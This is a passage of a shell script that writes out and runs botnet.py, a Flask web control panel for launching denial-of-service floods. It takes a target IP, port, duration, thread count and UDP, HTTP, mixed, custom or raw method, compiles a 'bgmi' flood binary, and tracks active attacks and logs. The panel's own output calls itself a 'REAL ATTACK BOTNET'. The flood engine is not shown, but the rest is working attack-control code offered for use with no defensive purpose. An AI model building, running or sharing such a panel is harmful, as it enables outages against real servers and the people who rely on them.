            document.getElementById('method_text').textContent = selectedMethod.toUpperCase();
            document.getElementById('target_text').textContent = ip + ':' + port;
            showNotification('✅ REAL ATTACK STARTED!', 'success');
            refreshStats();
            refreshLogs();
            refreshActive();
        } else {
            showNotification('❌ ' + data.message, 'error');
        }
    })
    .catch(e => showNotification('❌ ' + e, 'error'))
    .finally(() => {
        btn.disabled = false;
        btn.textContent = '🚀 START REAL ATTACK';
    });
}

function refreshStats() {
    fetch('/api/stats')
    .then(r => r.json())
    .then(data => {
        document.getElementById('total_attacks').textContent = data.total_attacks || 0;
        document.getElementById('active_attacks').textContent = data.active_attacks || 0;
        document.getElementById('uptime').textContent = data.uptime || '0s';
        document.getElementById('bgmi_status').textContent = data.bgmi_ready ? '✅' : '❌';
        
        if (data.compilation_status === 'success' || data.compilation_status === 'up_to_date') {
            document.getElementById('compile_status').innerHTML = '<div class="compile-status success">✅ bgmi ready</div>';
        } else if (data.compilation_status === 'failed') {
            document.getElementById('compile_status').innerHTML = '<div class="compile-status error">❌ Compilation failed</div>';
        }
    });
}

function refreshLogs() {
    fetch('/api/logs')
    .then(r => r.json())
    .then(data => {
        const container = document.getElementById('logs_container');
        if (data.logs && data.logs.length > 0) {
            container.innerHTML = data.logs.map(log => `
                <div class="log-entry">
                    <span class="time">${log.time || 'N/A'}</span>
                    <span class="method">${(log.method || 'N/A').toUpperCase()}</span>
                    <span class="target">${log.target || 'N/A'}:${log.port || 'N/A'}</span>
                    <span>${log.duration || 'N/A'}s</span>
                </div>
            `).join('');
        } else {
            container.innerHTML = '<div style="color:#666;text-align:center;padding:15px;">No logs</div>';
        }
    });
}

function refreshActive() {
    fetch('/api/attacks/active')
    .then(r => r.json())
    .then(data => {
        const container = document.getElementById('active_list');
        const attacks = data.attacks || {};
        const keys = Object.keys(attacks);
        if (keys.length > 0) {
            container.innerHTML = keys.map(id => {
                const a = attacks[id];
                return `
                    <div class="attack-item">
                        <div class="info">
                            <span>${a.target}:${a.port}</span>
                            <span>⏱️ ${a.duration}s</span>
                            <span>🧵 ${a.threads}</span>
                            <span class="badge badge-running">🔄 Running</span>
                        </div>
                    </div>
                `;
            }).join('');
        } else {
            container.innerHTML = '<div style="color:#666;text-align:center;padding:15px;">No active attacks</div>';
        }
    });
}

function clearLogs() {
    if (!confirm('Clear all logs?')) return;
    fetch('/api/logs/clear', { method: 'POST' })
    .then(r => r.json())
    .then(data => {
        if (data.success) {
            showNotification('✅ Logs cleared!', 'success');
            refreshLogs();
        }
    });
}

function downloadLogs() {
    window.location.href = '/api/logs/download';
}

function recompile() {
    if (!confirm('Recompile bgmi?')) return;
    showNotification('🔨 Compiling...', 'info');
    fetch('/api/compile', { method: 'POST' })
    .then(r => r.json())
    .then(data => {
        if (data.success) {
            showNotification('✅ Compiled!', 'success');
        } else {
            showNotification('❌ Failed!', 'error');
        }
        refreshStats();
    });
}

refreshStats();
refreshLogs();
refreshActive();
setInterval(() => { refreshStats(); refreshActive(); }, 3000);
setInterval(refreshLogs, 10000);
</script>
</body>
</html>
'''

# ============================================
# FLASK ROUTES
# ============================================

@app.route('/')
def index():
    return HTML

@app.route('/api/stats')
def api_stats():
    return jsonify(get_stats())

@app.route('/api/attack/start', methods=['POST'])
def api_start_attack():
    data = request.json
    target = data.get('target', '').strip()
    port = data.get('port')
    duration = data.get('duration')
    threads = data.get('threads', 100)
    method = data.get('method', 'udp')
    custom_payload = data.get('custom_payload', None)
    force = data.get('force', True)

    if not target:
        return jsonify({'success': False, 'message': 'Target required'})
    if not port or port <= 0 or port > 65535:
        return jsonify({'success': False, 'message': 'Invalid port'})
    if not duration or duration <= 0:
        return jsonify({'success': False, 'message': 'Invalid duration'})
    if duration > 540:
        return jsonify({'success': False, 'message': 'Max 540 seconds'})

    if method in ['udp', 'mixed'] and not os.path.exists(BINARY_FILE):
        if not auto_compile():
            return jsonify({'success': False, 'message': 'bgmi compilation failed'})

    attack_id = start_attack(target, port, duration, threads, method, custom_payload, force)
    return jsonify({'success': True, 'attack_id': attack_id})

@app.route('/api/attacks/active')
def api_active():
    return jsonify({'attacks': active_attacks})

@app.route('/api/logs')
def api_logs():
    return jsonify({'logs': attack_history[-100:]})

@app.route('/api/logs/clear', methods=['POST'])
def api_clear():
    global attack_history
    attack_history = []
    try:
        open(LOG_FILE, "w").close()
        return jsonify({'success': True})
    except:
        return jsonify({'success': False})

@app.route('/api/logs/download')
def api_download():
    try:
        return send_file(LOG_FILE, as_attachment=True, download_name='attack_logs.txt')
    except:
        return jsonify({'success': False})

@app.route('/api/compile', methods=['POST'])
def api_compile():
    success = auto_compile()
    return jsonify({'success': success})

# ============================================
# MAIN
# ============================================

def main():
    print("=" * 70)
    print("🔥 REAL ATTACK BOTNET - PORT 8080")
    print("=" * 70)
    
    if auto_compile():
        print("✅ bgmi is ready for REAL attacks!")
    else:
        print("⚠️ UDP attacks may not work")
    
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        print(f"\n🌐 http://localhost:{WEB_PORT}")
        print(f"🌐 http://{local_ip}:{WEB_PORT}")
    except:
        print(f"\n🌐 http://localhost:{WEB_PORT}")
    
    print("=" * 70)
    print("✅ REAL ATTACKS READY!")
    print("💀 UDP/HTTP/MIXED/CUSTOM/RAW attacks work")
    print("📡 Web Interface on Port 8080")
    print("=" * 70)
    
    app.run(host=WEB_HOST, port=WEB_PORT, debug=False, use_reloader=False, threaded=True)

if __name__ == "__main__":
    main()
EOF

# ============================================
# STEP 4: Make it Executable & Run
# ============================================

chmod +x botnet.py

# Run the botnet
python botnet.py